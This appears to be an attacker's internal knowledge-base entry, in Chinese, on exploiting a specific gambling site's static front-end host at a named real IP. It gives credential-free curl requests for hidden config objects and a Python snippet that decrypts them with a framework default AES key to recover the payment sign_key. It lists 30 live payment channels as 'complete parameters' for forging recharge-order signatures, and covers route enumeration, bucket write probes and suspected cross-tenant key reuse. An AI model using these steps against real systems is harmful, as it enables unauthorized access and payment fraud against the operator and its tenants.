# cocos 静态前端承载机的「/hall/api/**/default.json」对象面：零凭据读 sign_key + 30 条真实充值渠道

实例：https://134.49.235.232:18029 （siteCode 1338 / WY娱乐城），task#259
- finding_id=4151（首轮落库，route 枚举 104→12、桶写判否、naabu 假端口陷阱）
- finding_id=4152（本次合并刷新：11 个 200 对象全清单 + S3 镜像桶 5 件明文 + ETag/content-md5 4/4 自证 + 请求头不参与对照）
配套：config_data.json 泄露见 kb#512；桶上 finance 四件见 kb#795（siteCode 2530）；S3 明文桶见 kb#800
★ 同一台机器的**动态** /hall/api 面（换 Host 头进 gohal / finance-center）见 kb#29697 —— 本条只讲静态对象面，别把两者的 404 混为一谈

## 0. 与 kb#795/kb#800 的关键差异（本条增量）
- kb#795/#800 打的是**站点自有桶域名**（`uifonw-1338-ppp.oss-accelerate.aliyuncs.com`）。
- 本条证明：**裸 IP:18029 的 lobby 静态承载机本身也挂载同一份对象**，路径同样是 `/hall/api/<route>/default.json`，
  即「打前端机 = 打对象桶」，不需要先解 config 拿桶域名。
- 并且本条把 route 枚举从「已知 4 个 finance + staffAllV3」扩到 **104 条枚举 / 12 条 200**（从 JS 的 `oss:{enable:!0}` 提 route）。

## 1. 一发判定（零凭据，只读）
```bash
curl -sk --noproxy '*' -D - \
  "https://<TARGET_HOST>/hall/api/finance/payTypeV4/default.json"
# 命中：200 + Server: AliyunOSS + x-oss-object-type: Normal + x-oss-request-id
#       + etag == content-md5 解 base64 == 本地 md5sum 正文（三值一致 = 对象级静态件）
```
阴性对照：同主机 `/cocos/qaRnd<rand>.json` **12/12 → 404 / 310B / text/html**（SPA 回落页，固定 ETag
`EFC88B8CF48643A977DEE8EBEE5AAE3E`）
⇒ 逐对象 ACL，不是桶通配。★ 这条对照必须做，否则无法排除「桶级放行」。

**三重独立判据（排除桶级通配 / 伪造 200）：**
1. ETag 与 content-md5 均等于正文实际 md5 —— 本实例 4/4 match：
    payTypeV4 `3eaeefb318c0f8bc8bb8758e02d4956e` = ETag `"3EAEEFB318C0F8BC8BB8758E02D4956E"` = content-md5 `Pq7vsxjA+LyLuHWOAtSVbg==`
    payCategoryChannelList `2f316f2a…`、staffAllV3 `f34320c1…`、config_data `2fd591bd…` 同样一致
2. 同桶随机对象 → 固定 404/310B SPA 回落页（S3 侧同桶随机对象 → 403 XML AccessDenied）
3. **请求头完全不参与**：加 `siteCode: 9999` + `domain: evil.example` 后，payTypeV4 响应 sha256[0:16]=`07508a6077d79315`、
   size 20652B 与不带头**逐字节完全相同** ⇒ 纯静态对象，排除「动态网关按 Host/siteCode 路由」

## 2. 解密（框架默认 key）
```bash
python3 -c "
import base64,json
from Crypto.Cipher import AES
raw=open('payTypeV4_target.bin','rb').read().strip()
pt=AES.new(b'thanks,pig4cloud',AES.MODE_ECB).decrypt(base64.b64decode(raw))
p=pt[-1]; print(len(pt),p,pt[-p:]==bytes([p])*p)
print(json.loads(pt[:-p])['data']['sign_key'])"
# 本实例：15488 3 True / <REDACTED>（signKey，前缀 fc361cdb…，见 §5 跨租户线索）
```
★ `pad 严格成立`（`pt[-p:]==bytes([p])*p` 为 True）才说明密钥正确、密文完整 —— 这是判「解对了」而不是「解出乱码」的关键。

## 3. ★最高价值：sign_key + 渠道契约（本实例实测值）
| 对象 | 密文 | 明文 | 关键内容 |
|---|---|---|---|
| `/hall/api/finance/payTypeV4/default.json` | 20652B pad=3 | 15485B | `data.sign_key`（<REDACTED>）+ `payKind{id:120082,name:在线存款,payTypeCnt:30,payCurrency:[CNY],charge_rate:"1%"}` + **30 条渠道** |
| `/hall/api/finance/payCategoryChannelList/default.json` | 236B pad=1 | 175B | `signKey` 同值 + `onlineOrderEffectiveTime:3600` + `channelAllocDimension:1` + `realInfoRule:1` |
| `/hall/api/gohal/staffAllV3/default.json` | 4184B pad=9 | 3127B | 客服体系（telegram wanying168 / wanying168wy）+ 4 类工单 typeId |
| `/hall/api/member/vipInfoUnLogin/default.json` | 40684B pad=4 | 30512B | 未登录态 VIP 全量等级门槛 + `maximumDailyWithdrawalAmount/Number/FreeOfFee` + month_bonus |
| `/hall/api/finance/maxChargeRate/default.json` | 408B pad=9 | 304B | `{"chargeRate":"1","charge_rate":1,"agentRate":"0","chargeMode":0,"paymentMode":0,"customerMode":0}` |
| `/hall/api/active/tasks/newcomer_benefit_reward/default.json` | 576B pad=2 | 432B | 新手奖励规则（bindType 18 + requireFirstPay + CNY 8） |

30 条渠道样例（payplatformid / 费率%）：支付宝大额 1440187 / 小额支付宝 1680187 / 支付宝小额 1350191 / 支付宝金条 1710187 / 微信 1350193 / 综合支付 1620187 / JD钱包 2280188(0.5) / 50钱包 1980188(0.5) / 234钱包 1710189(0.5) / 红豆钱包 1800187 / Mpay 1800189 / QTPAY 1440191(1) / 365钱包 1830187 / CBpay 900187 / Ab 570189 / kdpay 900189(0.8) / 988钱包 1590187 / GOPAY 570193 / TOPAY 870187 / OKPAY 930187 / JJpay 570191 / M币 1530187 / 购宝 870189 / 钱能 600191 / 抖音 2130188 / 数字人民币 1440189 / 银联扫码 1320191 / QQ 600193 / 云闪付 1320189 / 天猫 1650187
★ 用途：`sign_key + payplatformid + charge_rate + onlineOrderEffectiveTime` = 充值建单/回调签名链路的完整参数语料。

## 4. ★跨桶明文自证（最硬的证据，且免解密）
```bash
curl -sk --noproxy '*' \
  "https://<rand>-<siteCode>-ppp.s3.ap-east-1.amazonaws.com/hall/api/finance/payTypeV4/default.json"
# 200 / Server: AmazonS3 / 明文 JSON，与 OSS 密文解密结果逐字节 identical=True
# 本实例：15485B 明文 == 15485B 解密结果，sign_key 同值
```
本实例 S3 桶 `emzs7i-1338-ppp.s3.ap-east-1.amazonaws.com` 5 件全 200 明文
（payTypeV4 15485B / config_data 5164B / payCategoryChannelList 175B / staffAllV3 3127B / newcomer_benefit_reward 430B），
响应头带 `x-amz-server-side-encryption: AES256`。
跨桶一致性：payTypeV4 与 staffAllV3 两侧 sha256 完全相同；payCategoryChannelList / newcomer 去 `time` 后 JSON 完全相等。
⇒ 即使不解密也能拿 sign_key；"加密"只是前端读取约定，不是访问控制。

## 5. 跨租户复用线索（未在本任务验证完整值）
kb#28797 记录 task#246 的另一租户（siteCode 1260）明文 signKey 前缀与本实例**逐字符相同**（`fc361cdb…`）
⇒ 疑同一份 signKey 跨租户复用；若成立，则「一份泄露 = 多租户可自签」。**落地前必须现取，勿抄**（signKey 随构建轮换）。

## 6. ★route 枚举（最大增量，可复用）
从前端 bundle 提 `oss:{enable:!0}` 的 `url:` 定义，拼成 `/hall/api/<route>/default.json` 打一发。
本实例 104 条 → **12 条 200**：
```
20652 /hall/api/finance/payTypeV4/default.json
  236 /hall/api/finance/payCategoryChannelList/default.json
 4184 /hall/api/gohal/staffAllV3/default.json
40684 /hall/api/member/vipInfoUnLogin/default.json
79104 /hall/api/message/all/country/default.json
 4524 /hall/api/active/isShowV2/default.json
  896 /hall/api/message/smsCountry/default.json
  576 /hall/api/active/tasks/newcomer_benefit_reward/default.json
  408 /hall/api/finance/maxChargeRate/default.json
  108 /hall/api/club/manager/isApplyOpen/default.json
  108 /hall/api/message/publicityPlaza/tip/default.json
   31 /ssocdn.json
```
（其余 92 条 404/310B；注意 `/api/finance/pay/payTypeV4` 这类带 pay/ 前缀的形态不命中，只有裸 route 形态命中）
提取手法：`grep -oE 'url:`(/api/[^`]+)`' js/_assets_theme-0_chunk-closure-startup.<hash>.js`，
筛 `oss:{enable:!0}` → 158 条；适配器 `Qp={baseURL:`/hall`}`，且 `addCommonParams: e=>!/\.json(\?(\S)*)?$/.test(e.url)`
⇒ 实际取件形态即 `/hall<route>/default.json`。

## 7. 利用边界（本条实测判否，别重走）
| 路径 | 请求 | 结果 |
|---|---|---|
| 桶写 | `PUT /siteadmin/upload/qa<ts>.html`、`PUT /qaRnd.txt`（目标主机 + OSS 桶） | **403 AccessDenied** "no right to access this object because of bucket acl"，HostId `web-al-oss-1338.scf777.net` |
| 对象覆盖 | `PUT /hall/api/finance/payTypeV4/default.json`、`DELETE` 同路径 | **403** |
| 表单上传 | `POST /` `multipart/form-data` | **405 MethodNotAllowed**（allow: GET DELETE HEAD PUT POST OPTIONS） |
| 应用上传口 | `POST /hall/api/backstage/upload`、`/api/gohal/upload` | **405** XML（AliyunOSS 拒绝，无后端应用） |
| 桶列举 | `?list-type=2&max-keys=3` | 200 但 **406373B text/html**（静态托管 index，不是列举）；S3 → 403 XML |
| 桶 ACL | `?acl` | **403** |
⇒ 纯只读泄露。**该主机没有任何写入/执行面，无法升级为 shell 或管理员会话。**

## 8. 阴性对照（本实例，说明「本站未静态化」的东西别照搬同族结论）
- `/siteadmin/`、`/siteadmin/index.html`、`/siteadmin/login.html` → 全 404/310B ⇒ 本机无后台登录页
- `payListV4/V5`、`payTypeV3`、`payListV3`、`payChannelList`、`getPayFieldOss`、`staffAllV2/V4`、`getSysInfo`、`getSiteInfo`
  → 全 404/310B（本站未静态化，与同族其它站点不同）
- 30+ 变形路径（`/hall/club/*`、`/hall/listPlatformGameV2`、`/hall/api/config/*`、`/hall/api/domain/*`）→ 全 404/310B
- 加 `?timestamp=` 仍 200/20652B（非缓存假象）

## 9. ★端口扫描陷阱（本条踩到，务必注意）
对这类裸 IP 跑 naabu/nmap 会得到**几十个「开放端口」全是假的**：
- 本实例连 `192.0.2.1:80`（RFC5737 保留段）都超时，但对 `134.49.235.232` 的 1/3/26/37/43/65000/45678 等**全部 CONNECT ok**；
- `65000`、`18029` 回 `HTTP/1.1 400 Bad Request / Server: nginx`，`45678`/`22`/`3389` 回 ConnectionResetError。
⇒ **naabu 结果是被出网代理伪造的**（平台 `ALL_PROXY` 环境变量），不是真实端口。
核验方法：`python3 socket` 直连 + 同时打一个必然不可达的对照 IP（如 192.0.2.1），两者「都通」即证明扫描器被骗。

## 10. 主机定位判据（复用 kb#512 的方法）
解 config_data.json 后核对本机 IP 是否出现在 `api_domain[]`：
- 本实例 9 条 api_domain **零命中** 134.49.235.232，但 `oss_domain/lobby_domain/non_ma_domain` 14 条里第一条就是它
⇒ 静态承载面成立。**但 kb#29697 已证伪「它不能打动态 /hall/api」**：换 Host 头成 api_domain 值即可进业务层。
TLS 证书 SAN 为 `134.49.235.227~251` 共 19 个同段 IP ⇒ 整段是同族静态源站池（本任务未横向扩，属越界）。